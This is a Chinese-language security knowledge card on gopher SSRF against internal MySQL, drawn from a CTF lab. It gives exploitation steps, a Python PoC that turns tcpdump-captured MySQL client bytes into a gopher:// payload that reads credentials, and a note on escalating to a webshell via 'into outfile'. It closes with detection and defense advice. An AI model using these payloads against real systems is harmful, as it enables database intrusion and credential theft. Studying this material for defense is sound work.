---
id: web-generic-ssrf-curl-gopher-mysql-tcpdump-replay
title: Gopher SSRF 打内网 MySQL：tcpdump 抓取真实客户端会话原始字节，URL 编码后经 gopher 重放执行 SQL 读取账号
type: scenario
domain: web
path: web/generic/ssrf
technique: gopher-mysql-tcpdump-replay
aliases:
- gopher 打 MySQL
- tcpdump 构造 gopher 载荷
- MySQL 协议重放
- SSRF 读数据库账号
- curl gopher SSRF
- 原始 MySQL 协议包
tags:
- ssrf
- gopher
- mysql
- tcpdump
- protocol-smuggling
- php
- curl
- credential-theft
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V757
  verified_at: '2026-11-14T13:51:25+08:00'
  notes: 已对照原文与 img/06-16 核对：图06/11 docker ps 定位 e2c90d571d32（web-ssrf-4，3306/tcp）、图07 Pid 3602、图08 nsenter、图09 mysql 容器 eth0=172.21.0.4、图10 tcpdump -i eth0 port 3306 -w /var/www/html/mysql.pcap（13 包）、图12 docker inspect 得 IP、图13 mysql -h 172.21.0.4 -uweb 无密码登入，use ssrf; select * from user 得 admin/admin123、图14 Wireshark 追踪 TCP 流客户端→服务端 332 字节原始数据、图15 hex 转 gopher URL 脚本输出、图16 重放回显 5.6.48/information_schema/ssrf/user/adminadmin123，均与卡片一致；空口令账号认证响应不依赖 salt 的成立条件解释与原文 -uweb 无密码一致。dedup 边界：top 候选 web-generic-ssrf-fsockopen-gopher-mysql-raw-protocol 同为 gopher→MySQL，但其为 fsockopen 直写 socket（需去 _）+ Gopherus 构造包，本卡为 curl gopher（保留 /_）+ tcpdump 抓真实会话重放（含空口令 salt 无关性），dedup_review 理由成立，保留两张；dup-scan.json 无涉及本篇 pair。原文为 CTF 靶场、未标注受影响版本，不设 affected_versions；frontmatter 无 sources/source_url。未验证点：未复跑抓包重放。
---

## 一句话结论

PHP SSRF 若允许把用户 URL 交给 curl 且支持 `gopher://`，攻击者可先对同一 MySQL 实例建立一次正常客户端会话并用 `tcpdump` 抓取客户端→服务端的原始字节（认证响应 + COM_QUERY 包），把整段十六进制流 URL 编码后拼成 `gopher://<内网MySQL>:3306/_<编码数据>` 经 SSRF 发送，MySQL 端逐包处理即执行其中的 SQL（如 `use ssrf; select * from user;`），从而在只拿到 SSRF 时读出数据库账号密码等敏感数据。

## 原理

- **gopher 是任意字节流发送器**：curl/ssrf 客户端访问 `gopher://host:port/_<data>` 时，会把 URL 解码后的 `<data>` 原样写入 TCP 连接；MySQL 协议是「长度 + 序号 + payload」的二进制包序列，只要字节流符合协议，就能完成认证与查询，无需 HTTP。
- **抓包构造载荷**：MySQL 客户端会话的客户端→服务端方向包含：对服务端 greeting 的认证响应包（用户名、auth plugin、auth token 等）与随后的 `COM_QUERY` 包。用 `tcpdump -i eth0 port 3306 -w mysql.pcap` 在目标（或同实例）抓包，Wireshark 选「追踪 TCP 流」导出客户端→服务端原始数据，得到可直接重放的字节串。
- **为什么能认证成功**：MySQL `mysql_native_password` 的认证响应依赖服务端 greeting 里的随机 salt，正常情况下换一次连接 salt 就变、抓到的响应包会失效。原文环境成立的关键是该账号（`web`）为**空密码**：客户端 auth 响应长度为 0，不依赖 salt，服务端在空密码校验下直接通过；随后重放的查询包正常执行。若账号有密码，必须用协议感知工具（如 Gopherus）按目标 salt 现算认证包，或攻击者已知凭据并具备构造能力。
- **载荷拼接**：把抓包得到的客户端字节流转成十六进制，按两字符一组加 `%` 形成 URL 编码串，前面接 `curl gopher://127.0.0.1:3306/_`（curl 的 gopher 实现会把 `/_` 之后的编码数据解码发送，`_` 本身是 curl 语法不传给服务端；若 SSRF 实现是 `fsockopen` 直接写 socket，则需去掉 `_`）。
- **数据回显**：SSRF 响应（`curl_exec` 的 output）包含 MySQL 返回的原始数据包，其中可见查询结果（原文回显了 `admin/admin123` 等 user 表内容）；也可把查询改为 `select @@version_comment`、`show databases`、`show tables`、`select * from mysql.user` 等逐步枚举。
- **前置依赖**：需要一次与目标同实例（或 salt 兼容/空密码）的合法会话用于抓包；原文为 CTF 环境，选手可在 mysql 容器内执行 tcpdump 与 mysql 客户端，实战中可用自己掌握的镜像/同版本服务，或对空口令账号直接构造协议包。

## 触发条件

- SSRF 入口由用户控制完整 URL，执行端（PHP curl 或类似库）允许 `gopher://` 协议且能回显响应。
- 目标内网存在 MySQL（常见 3306），可被 SSRF 主机访问。
- 目标 MySQL 账号为空口令（原文 `-uweb` 无密码），或攻击者可获取/构造可用认证包（已知密码且能处理 salt）。
- 攻击者能捕获一次真实客户端会话（CTF 中进入容器；实战中在自建同版本实例上抓取、或直接使用协议工具构造）。

## 利用步骤

1. 确认 SSRF 协议面：测试 `gopher://127.0.0.1:3306/_...` 能否发出并与内网 MySQL 建立连接（可用响应/报错判断端口开放）。
2. 在可控制的一端（CTF 环境进入 mysql 容器）启动抓包：`tcpdump -i eth0 port 3306 -w /tmp/mysql.pcap`；若 SSRF 与 MySQL 不在同网络，按可达接口抓包。
3. 用正常客户端执行目标 SQL（如 `mysql -h <ip> -uweb` 后 `use ssrf; select * from user;`），随后停止抓包（Ctrl-C）。
4. Wireshark 打开 pcap，选中一条客户端→服务端的包 →「追踪 TCP 流」，导出该方向的原始数据为十六进制串。
5. 用脚本把十六进制转为 URL 编码（每字节 `%xx`），拼成 `gopher://<mysql_ip>:3306/_<编码串>`；确认 curl 语义下保留 `/_`、fsockopen 语义下去掉 `_`。
6. 把该 gopher URL 作为 SSRF 参数发送，读取响应中的 MySQL 返回包，得到查询结果（原文拿到 user 表 admin/admin123）。
7. 按需把载荷中的 SQL 换成只读枚举语句；注意重放认证对 salt 的依赖性（空密码账号可用，强密码账号需协议感知构造）。

## PoC

```python
# 十六进制字符串 → curl gopher URL（原文脚本）
def result(s):
    a = [s[i:i+2] for i in range(0, len(s), 2)]
    return "curl gopher://127.0.0.1:3306/_%" + "%".join(a)

# 抓包导出的客户端→服务端字节（截取开头示意；原文为认证响应 + 多条 COM_QUERY）
s = "bb00000185a69f20000000012d000000...0073656c656374202a2066726f6d20757365720100000001"
print(result(s))
```

```text
# 生成的 SSRF 载荷（放入 url 参数或请求头）
gopher://172.21.0.4:3306/_%bb%00%00%01%85%a6%9f%20%00%00...%01

# 重放的查询序列（抓包会话中）：
#   select @@version_comment limit 1 / SELECT DATABASE() / show databases / show tables / user / select * from user
# 响应回显（原文）：5.6.48 ... ssrf ... user 表 1 admin admin123
```

## 变体与关联

- **Gopherus 构造认证包**：不抓包时用 Gopherus 按已知用户名/密码生成 MySQL gopher 载荷，适用于非空口令但 salt 可预测/工具适配的场景；见 `[[web-generic-ssrf-fsockopen-gopher-mysql-raw-protocol]]`（fsockopen 直写 socket，需去掉开头 `_`）。
- **curl gopher 打其他内网服务**：同一 gopher 技巧可构造 Redis RESP、FastCGI、HTTP 管理接口请求，见 `[[web-generic-ssrf-curl-gopher-loopback-admin]]`、`[[web-generic-ssrf-gopher-fastcgi-fpm-auto-prepend]]`、`[[web-generic-ssrf-redis-inline-protocol-crlf]]`。
- **抓包复用思路**：任何明文协议（MySQL/Redis/FastCGI/SMTP）都可用「正常会话抓包 → 原始字节 URL 编码 → gopher 重放」快速构造载荷，尤其适合认证逻辑复杂、手工拼包困难的协议；抓包环境可以是自建同版本服务或 CTF 容器。
- **从读数据到写文件**：MySQL 侧可进一步 `select ... into outfile` 写 webshell（需 FILE 权限/secure_file_priv 允许），把 SSRF 升级为 RCE。

## 检测与防御

- 检测：出站请求中出现 `gopher://`、`dict://` 等非 HTTP scheme；服务器向 3306 等数据库端口发起连接；MySQL 日志中出现来源为 Web 服务器的异常连接与查询（尤其 `show databases`/`select * from user`）。
- 防御：SSRF 出口只允许 `http/https` 并做域名白名单，禁用 `gopher/dict/file/ldap` 等 scheme；出站网络策略限制 Web 服务器访问数据库网段，数据库只监听内网/本机并最小化账号权限。
- 防御：MySQL 账号不允许空口令，使用强密码与 `mysql_native_password`/`caching_sha2_password` 正常 salt 校验，降低抓包重放成功率；开启审计日志与异常查询告警。
- 防御：SSRF 响应不要回显原始内容（限制返回长度/类型），减少协议探测与数据外带面。
